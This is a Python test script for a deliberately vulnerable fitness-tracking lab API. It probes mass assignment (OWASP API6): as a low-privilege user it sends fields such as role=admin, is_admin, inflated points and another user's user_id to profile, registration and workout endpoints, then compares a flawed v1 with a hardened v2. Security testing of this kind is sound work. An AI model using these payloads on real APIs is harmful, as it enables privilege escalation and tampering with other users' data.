#!/usr/bin/env python3
"""Mass assignment tester (OWASP API6:2019) for the FitTrack lab API.

As the low-privilege lab user "bob" it:
  1. records a baseline (admin endpoint, premium endpoint, DB row),
  2. sends each extra property from payloads/mass_assignment.json alongside a
     legitimate profile update (PUT /users/me),
  3. confirms persistence by reading the lab database directly,
  4. proves impact by re-trying the admin and premium endpoints,
  5. tests registration and workout creation for the same flaw.
Every step is repeated against the hardened v2 API, which must refuse the
request and leave the database unchanged.

Run the lab API first:  python app/fitness_api.py
Then:                   python scripts/test_mass_assignment.py
"""
import os
import sqlite3

from common import (APP_DIR, base_url, load_json, login, print_row, reset_lab,
                    save_evidence, send)

DB = {"v1": os.path.join(APP_DIR, "fittrack_v1.db"),
      "v2": os.path.join(APP_DIR, "fittrack_v2.db")}
BOB = 3


def db_row(ver, table, where, args):
    conn = sqlite3.connect(DB[ver])
    conn.row_factory = sqlite3.Row
    row = conn.execute(f"SELECT * FROM {table} WHERE {where}", args).fetchone()
    conn.close()
    return dict(row) if row else None


def privileged_checks(base, ver, token):
    a, _, _, _ = send("GET", f"{base}/api/{ver}/admin/users", token=token)
    p, _, _, _ = send("GET", f"{base}/api/{ver}/premium/plan", token=token)
    return {"admin_endpoint": a, "premium_endpoint": p}


def test_profile_update(base, results, payloads):
    print("\n[API6 #1] Extra properties on PUT /users/me  (as bob)")
    for ver in ("v1", "v2"):
        token = login(base, ver, "bob")
        before_priv = privileged_checks(base, ver, token)
        print(f"  {ver} baseline: admin endpoint -> {before_priv['admin_endpoint']}, "
              f"premium endpoint -> {before_priv['premium_endpoint']}")
        for p in payloads:
            field, value = p["field"], p["value"]
            before = db_row(ver, "users", "id = ?", (BOB,))
            status, body, _, _ = send("PUT", f"{base}/api/{ver}/users/me", token=token,
                                      json={"display_name": "Bob M.", field: value})
            after = db_row(ver, "users", "id = ?", (BOB,))
            persisted = after is not None and field in after and after[field] == value
            changed = sorted(k for k in (before or {}) if before[k] != (after or {}).get(k))
            vuln = persisted or (after is None)            # row moved/vanished
            verdict = "VULN" if vuln else ("BLOCKED" if ver == "v2" else "safe")
            print_row(verdict, f"{ver} {field}={value!r}", status,
                      f"persisted={persisted}; db columns changed: {changed or 'none'}")
            results.append({"test": "profile_mass_assignment", "version": ver,
                            "field": field, "value": value, "category": p["category"],
                            "status": status, "persisted": persisted,
                            "db_columns_changed": changed, "vulnerable": vuln,
                            "response": body})
        after_priv = privileged_checks(base, ver, token)
        escalated = after_priv["admin_endpoint"] == 200 or after_priv["premium_endpoint"] == 200
        verdict = "VULN" if escalated else "BLOCKED"
        print_row(verdict, f"{ver} impact: re-try privileged endpoints",
                  f"{after_priv['admin_endpoint']}/{after_priv['premium_endpoint']}",
                  "admin/premium access gained" if escalated else "no access gained")
        results.append({"test": "privilege_impact", "version": ver,
                        "before": before_priv, "after": after_priv,
                        "vulnerable": escalated})


def test_register(base, results):
    print("\n[API6 #2] Privileged properties on POST /register")
    attack = {"username": "mallory", "email": "mallory@evil.test",
              "password": "Mallory!2345", "role": "admin", "is_admin": 1,
              "subscription_tier": "enterprise", "reward_points": 50000,
              "is_verified": 1}
    for ver in ("v1", "v2"):
        status, body, _, _ = send("POST", f"{base}/api/{ver}/register", json=attack)
        row = db_row(ver, "users", "username = ?", ("mallory",))
        admin_status = None
        if status == 201:
            _, lb, _, _ = send("POST", f"{base}/api/{ver}/login",
                               json={"username": "mallory", "password": "Mallory!2345"})
            admin_status, _, _, _ = send("GET", f"{base}/api/{ver}/admin/users",
                                         token=lb.get("token"))
        vuln = bool(row and row.get("role") == "admin")
        verdict = "VULN" if vuln else ("BLOCKED" if ver == "v2" else "safe")
        detail = (f"stored role={row.get('role')}, tier={row.get('subscription_tier')}, "
                  f"points={row.get('reward_points')}; admin endpoint -> {admin_status}"
                  if row else f"no account created: {body}")
        print_row(verdict, f"{ver} register with role=admin etc.", status, detail)
        results.append({"test": "register_mass_assignment", "version": ver,
                        "payload": attack, "status": status, "stored_row": row,
                        "admin_endpoint_status": admin_status, "vulnerable": vuln,
                        "response": body})
    # The legitimate path must still work on v2.
    ok = {"username": "mallory", "email": "mallory@example.test", "password": "Mallory!2345"}
    status, body, _, _ = send("POST", f"{base}/api/v2/register", json=ok)
    row = db_row("v2", "users", "username = ?", ("mallory",))
    print_row("OK" if status == 201 and row["role"] == "member" else "ERROR",
              "v2 register with allowed fields only", status,
              f"stored role={row and row['role']}, tier={row and row['subscription_tier']}")
    results.append({"test": "register_legit", "version": "v2", "payload": ok,
                    "status": status, "response": body})


def test_workouts(base, results):
    print("\n[API6 #3] Server-owned properties on POST /workouts  (as bob)")
    cases = [
        ("points inflation + fake coach badge",
         {"activity": "running", "duration_min": 30, "calories": 300,
          "points": 100000, "verified_by_coach": 1}),
        ("forge workout onto alice's account",
         {"activity": "running", "duration_min": 5, "calories": 40,
          "user_id": 2, "notes": "posted by bob"}),
    ]
    reset_lab(base)   # bob's v1 password was overwritten in test #1
    for ver in ("v1", "v2"):
        token = login(base, ver, "bob")
        for label, payload in cases:
            status, body, _, _ = send("POST", f"{base}/api/{ver}/workouts",
                                      token=token, json=payload)
            w = body.get("workout", {}) if isinstance(body, dict) else {}
            row = db_row(ver, "workouts", "id = ?", (w.get("id"),)) if w.get("id") else None
            tampered = bool(row) and any(
                row.get(k) == v for k, v in payload.items()
                if k in ("points", "verified_by_coach", "user_id"))
            verdict = "VULN" if tampered else ("BLOCKED" if ver == "v2" else "safe")
            detail = (f"stored user_id={row['user_id']}, points={row['points']}, "
                      f"verified_by_coach={row['verified_by_coach']}" if row else short_err(body))
            print_row(verdict, f"{ver} {label}", status, detail)
            results.append({"test": "workout_mass_assignment", "version": ver,
                            "case": label, "payload": payload, "status": status,
                            "stored_row": row, "vulnerable": tampered,
                            "response": body})
    token = login(base, "v2", "bob")
    status, body, _, _ = send("POST", f"{base}/api/v2/workouts", token=token,
                              json={"activity": "running", "duration_min": 30, "calories": 300})
    print_row("OK" if status == 201 else "ERROR", "v2 legitimate workout", status,
              f"server-derived points={body.get('workout', {}).get('points')}")
    results.append({"test": "workout_legit", "version": "v2", "status": status,
                    "response": body})


def short_err(body):
    return body.get("error", body) if isinstance(body, dict) else body


def main():
    base = base_url()
    payloads = load_json("mass_assignment.json")
    print(f"=== Mass Assignment test suite against {base} ===")
    print(f"    payloads: payloads/mass_assignment.json ({len(payloads)} properties)")
    reset_lab(base)
    results = []
    test_profile_update(base, results, payloads)
    test_register(base, results)
    test_workouts(base, results)
    save_evidence("mass_assignment_results", results)


if __name__ == "__main__":
    main()
